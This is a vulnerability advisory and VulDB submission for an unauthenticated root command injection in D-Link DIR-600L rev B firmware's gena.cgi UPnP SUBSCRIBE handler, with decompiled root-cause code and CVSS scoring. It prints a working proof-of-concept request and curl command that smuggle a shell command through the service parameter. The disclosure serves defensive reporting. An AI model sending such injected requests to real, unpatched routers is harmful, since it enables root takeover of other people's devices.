# [CVE-TBD] D-Link DIR-600L REVB 2.17b02 OS Command Injection (CWE-78), Missing Authentication (CWE-306)

## VulDB Submission Fields

- Vendor: D-Link
- Product: DIR-600L REVB
- Version or Commit: 2.17b02
- Vulnerability: OS Command Injection (CWE-78), Missing Authentication (CWE-306)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A command injection vulnerability was discovered in D-Link DIR-600L firmware v2.17b02 (hardware revision B, the latest and final firmware for this revision; the product is End-of-Life). The UPnP GENA subscription handler gena.cgi copies the service query parameter of a SUBSCRIBE request without any filtering into a shell command string (NOTIFY:0:sh /var/run/<service>_<pid>.sh) that the xmldb daemon executes with root privileges. UPnP GENA is unauthenticated by design; the request only needs NT: upnp:event, a CALLBACK URL and a valid TIMEOUT header. Reproduction: curl -g -X SUBSCRIBE -H 'NT: upnp:event' -H 'CALLBACK: <http://127.0.0.1/notify>' -H 'TIMEOUT: Second-1800' 'http://<router-ip>:49152/gena.cgi?service=x&echo${IFS}PWNED>/tmp/gp;' returns HTTP 200 and the marker file is created on the device by a root process. An unauthenticated LAN-side attacker obtains arbitrary remote command execution as root, i.e. full device takeover. Same root cause as CVE-2019-17621 (DIR-859), CVE-2025-13562 (DIR-852) and CVE-2024-23624 (DAP-1650); DIR-600L rev B was not listed as affected in any of them. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

# CVE-TBD: Unauthenticated OS command injection in D-Link DIR-600L gena.cgi (UPnP GENA SUBSCRIBE service parameter)

## Summary

D-Link DIR-600L (rev B) firmware 2.17b02 — the latest and final firmware for
this hardware revision — contains an unauthenticated OS command injection in
the UPnP GENA event subscription handler `gena.cgi`. The `service` query
parameter of a `SUBSCRIBE` request is copied without any filtering into a
shell command line that is executed with root privileges by the xmldb daemon.
A remote, unauthenticated attacker on the LAN side (or any network segment
that can reach the UPnP HTTP service) can execute arbitrary commands as root
and fully compromise the device.

## Affected Product

- Vendor: D-Link
- Product: DIR-600L, hardware revision B (firmware image shared with DIR-600 rev Bx)
- Firmware: 2.17b02 (`DIR-600Bx_FW217b02.bin`, build 2014-03-13), the **latest**
 REVB release published on D-Link's official legacy support site
 (`legacyfiles.us.dlink.com/DIR-600L/REVB/FIRMWARE/`, released 2014-05-23).
 The product is End-of-Life; no fix is available or expected.
- Firmware MD5: `2f953ec274caeab6bc643045da56ab29`

## Vulnerability Details

- Type: OS Command Injection (CWE-78); Missing Authentication for Critical Function (CWE-306)
- Root cause:

`genacgi_main` (offset 0x0040f4e8 in `htdocs/cgibin`) handles UPnP GENA
`SUBSCRIBE` requests. For a new subscription it takes everything after
`?service=` in the request URI — with no filtering, no decoding restriction
and no length check — and passes it to the subscription routine at
`FUN_0040efb0`, which builds a timer command string (decompiled):

```c
// FUN_0040efb0 (gena_subscribe), htdocs/cgibin
sprintf(auStack_228, "NOTIFY:0:sh %s/%s_%d.sh", "/var/run", service, getpid());
xmldbc_timer(0, 0, auStack_228); // xmldb daemon evaluates the timer via system()
```

The xmldb daemon runs as root and executes the `NOTIFY:0:...` timer payload
through a shell immediately. Because the attacker fully controls `service`,
shell metacharacters in the parameter break out of the intended path and
inject arbitrary commands.

UPnP GENA is unauthenticated by design; no session, cookie or credential of
any kind is required. The only formal requirements of the request are:

- no `HTTP_SID` header (i.e. a new subscription),
- `NT: upnp:event`,
- a `CALLBACK:` URL of the form `<http://...>`,
- a syntactically valid `TIMEOUT: Second-<n>` header.

On a real device the UPnP HTTP service is enabled by default and listens on
the LAN side on TCP port 49152 (defnodes S90/S91; `httpsvcs.php` links
gena.cgi into its docroot).

## Proof of Concept (non-destructive)

The PoC writes a marker file into the device's tmpfs (`/tmp`, volatile,
removed on reboot). It does not modify any persistent configuration.

Request (no credentials of any kind; with curl use `-g` to disable URL
globbing, and `${IFS}` to avoid literal spaces in the URI):

```
SUBSCRIBE /gena.cgi?service=x&echo${IFS}PWNED_GENA_FINAL>/tmp/gp_final; HTTP/1.1
Host: <target>
NT: upnp:event
CALLBACK: <http://127.0.0.1/notify>
TIMEOUT: Second-1800
```

Equivalent curl form against a real device (UPnP service on port 49152):

```
curl -g -X SUBSCRIBE \
 -H 'NT: upnp:event' \
 -H 'CALLBACK: <http://127.0.0.1/notify>' \
 -H 'TIMEOUT: Second-1800' \
 'http://<router-ip>:49152/gena.cgi?service=x&echo${IFS}PWNED_GENA_FINAL>/tmp/gp_final;'
```

Observed result:

```
HTTP_CODE: 200
marker file /tmp/gp_final content: PWNED_GENA_FINAL
```

The injected command executed with root privileges and the marker file was
created on the device (full transcript: `evidence/gena_rce_transcript.txt`).

Control case: a normal, well-formed subscription
(`service=upnp.org:serviceId:WANIPConn1` style value) returns HTTP 200 and
creates the expected `/var/run/<service>_<pid>.sh` notify script — confirming
that the injected payload travels down exactly the intended code path.

## Impact

An unauthenticated remote attacker who can reach the UPnP HTTP service
(listening on the LAN side by default) obtains arbitrary command execution as
root: full device takeover, persistent implant installation, traffic
interception, and use of the router as a botnet node or attack pivot.

This is the same root-cause pattern as CVE-2019-17621 (DIR-859, listed in
CISA's Known Exploited Vulnerabilities catalog), CVE-2025-13562 (DIR-852) and
CVE-2024-23624 (DAP-1650). DIR-600L rev B was never listed as an affected
product in any of those disclosures; this advisory documents the independent
instance on this product.

## CVSS 3.1

`CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` — **8.8 (High)**

Adjacent-network attacker (UPnP service is LAN-facing by default), no
privileges or user interaction required, trivially exploitable, complete
confidentiality/integrity/availability impact.

## Discovery

Vendor notified: <date-of-email> (product is EOL; no response expected).

## Proof of Concept

See the poc file(s) in this directory.
